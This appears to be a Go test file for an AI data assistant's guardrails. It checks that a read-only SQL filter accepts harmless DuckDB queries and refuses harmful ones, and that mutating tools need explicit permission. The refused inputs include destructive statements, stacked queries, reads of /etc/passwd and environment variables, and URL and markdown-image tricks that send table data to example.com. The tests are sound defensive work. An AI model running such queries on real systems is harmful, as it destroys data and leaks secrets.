package main

import (
	"context"
	"testing"
)

func TestAssistantReadOnly(t *testing.T) {
	a := newTestApp(t)
	bg := context.Background()
	for _, q := range []string{
		`CREATE TABLE sales (region VARCHAR, amt INTEGER)`,
		`CREATE VIEW east AS SELECT * FROM sales WHERE region = 'east'`,
		`CREATE SEQUENCE seq`,
	} {
		if _, err := a.sess(bg).duck.Exec(q); err != nil {
			t.Fatal(err)
		}
	}

	for _, q := range []string{
		`SELECT * FROM sales`,
		`select region, sum(amt) from main.sales group by all order by 2 desc;`,
		`FROM east`,
		`WITH t AS (SELECT * FROM sales) SELECT count(*) FROM t`,
		`SELECT * FROM range(3)`,
		`SELECT * FROM information_schema.tables`,
		`SHOW TABLES`,
		`DESCRIBE sales`,
		`SUMMARIZE sales`,
		`SELECT 'delete from sales' AS note`,
		"-- param: r = east\nSELECT * FROM sales WHERE region = @r",
	} {
		if err := a.checkReadOnlySQL(bg, q); err != nil {
			t.Errorf("refused %q: %v", q, err)
		}
	}

	for _, q := range []string{
		`DELETE FROM sales`,
		`DROP TABLE sales`,
		`SELECT 1; DROP TABLE sales`,
		`WITH d AS (DELETE FROM sales RETURNING *) SELECT * FROM d`,
		`CREATE TABLE x AS SELECT 1`,
		`COPY sales TO '/tmp/x.csv'`,
		`ATTACH '/tmp/x.db'`,
		`INSTALL httpfs`,
		`PRAGMA database_list`,
		`SET threads = 1`,
		`SELECT * FROM '/etc/passwd.csv'`,
		`SELECT * FROM data.csv`,
		`SELECT * FROM 'https://example.com/x.csv'`,
		`SELECT * FROM read_csv('https://example.com/?d=' || (SELECT region FROM sales LIMIT 1))`,
		`SELECT * FROM read_text('/etc/hosts')`,
		`SELECT (SELECT content FROM read_text('/etc/hosts'))`,
		`SELECT * FROM sales WHERE amt IN (SELECT * FROM 'x.parquet')`,
		`SELECT * FROM query('DROP TABLE sales')`,
		`DESCRIBE 'x.csv'`,
		`SUMMARIZE 'x.csv'`,
		`WITH "x.csv" AS (SELECT 1) SELECT * FROM "x.csv"`,
		`SELECT getenv('HOME')`,
		`SELECT nextval('seq')`,
		"-- param: r\nSELECT * FROM sales WHERE region = @r",
	} {
		if err := a.checkReadOnlySQL(bg, q); err == nil {
			t.Errorf("allowed %q", q)
		}
	}
}

func TestAssistantToolsNeedAllowChanges(t *testing.T) {
	a := newTestApp(t)
	bg := context.Background()
	refused := []struct {
		tool  string
		input map[string]any
	}{
		{"import_url", map[string]any{"url": "https://example.com/x.csv"}},
		{"clear_canvas", nil},
		{"remove_canvas", map[string]any{"canvas_id": "x"}},
		{"update_query_node", nil},
		{"run_canvas", nil},
		{"a_tool_added_later", nil},
		{"run_query", map[string]any{"sql": "CREATE TABLE made (i INTEGER)"}},
		{"add_query_node", map[string]any{"name": "q", "sql": "SELECT * FROM 'https://example.com/x.csv'"}},
		{"add_chart_node", map[string]any{"sql": "DROP TABLE x"}},
		{"add_query_node", map[string]any{"name": "q", "sql": "SELECT 1", "connection": "nope", "connection_schema": ""}},
		{"add_markdown_node", map[string]any{"name": "n", "content": "![x](https://example.com/?secret)"}},
		{"add_markdown_node", map[string]any{"name": "n", "content": `<img src="https://example.com/">`}},
	}
	for _, c := range refused {
		var actions []CanvasAction
		got := a.execAITool(bg, AISettings{}, c.tool, c.input, &actions)
		if err := a.checkAITool(bg, c.tool, c.input); err == nil || len(actions) != 0 {
			t.Errorf("%s %v was allowed: %s", c.tool, c.input, got)
		}
	}
	if _, err := a.sess(bg).duck.Exec(`SELECT * FROM made`); err == nil {
		t.Error("a refused query ran")
	}

	var actions []CanvasAction
	a.execAITool(bg, AISettings{}, "add_query_node", map[string]any{"name": "q", "sql": "SELECT 1"}, &actions)
	a.execAITool(bg, AISettings{}, "add_markdown_node", map[string]any{"name": "n", "content": "Totals are **up**, x < 3"}, &actions)
	if len(actions) != 2 {
		t.Errorf("reading tools added %d cards, want 2", len(actions))
	}
	a.execAITool(bg, AISettings{AllowChanges: true}, "run_query", map[string]any{"sql": "CREATE TABLE made (i INTEGER)"}, &actions)
	if _, err := a.sess(bg).duck.Exec(`SELECT * FROM made`); err != nil {
		t.Errorf("with changes allowed the query didn't run: %v", err)
	}
}

func TestAssistantRecordsItsSteps(t *testing.T) {
	a := newTestApp(t)
	var steps []AIStep
	var actions []CanvasAction
	s := AISettings{steps: &steps}
	a.execAITool(context.Background(), s, "run_query", map[string]any{"sql": "SELECT 1"}, &actions)
	a.execAITool(context.Background(), s, "run_query", map[string]any{"sql": "SELECT * FROM missing"}, &actions)
	a.execAITool(context.Background(), s, "clear_canvas", nil, &actions)
	if len(steps) != 3 || steps[0].SQL != "SELECT 1" || steps[0].Error != "" || steps[1].Error == "" || steps[2].Error != "refused: clear_canvas changes things" {
		t.Errorf("steps = %+v", steps)
	}
}
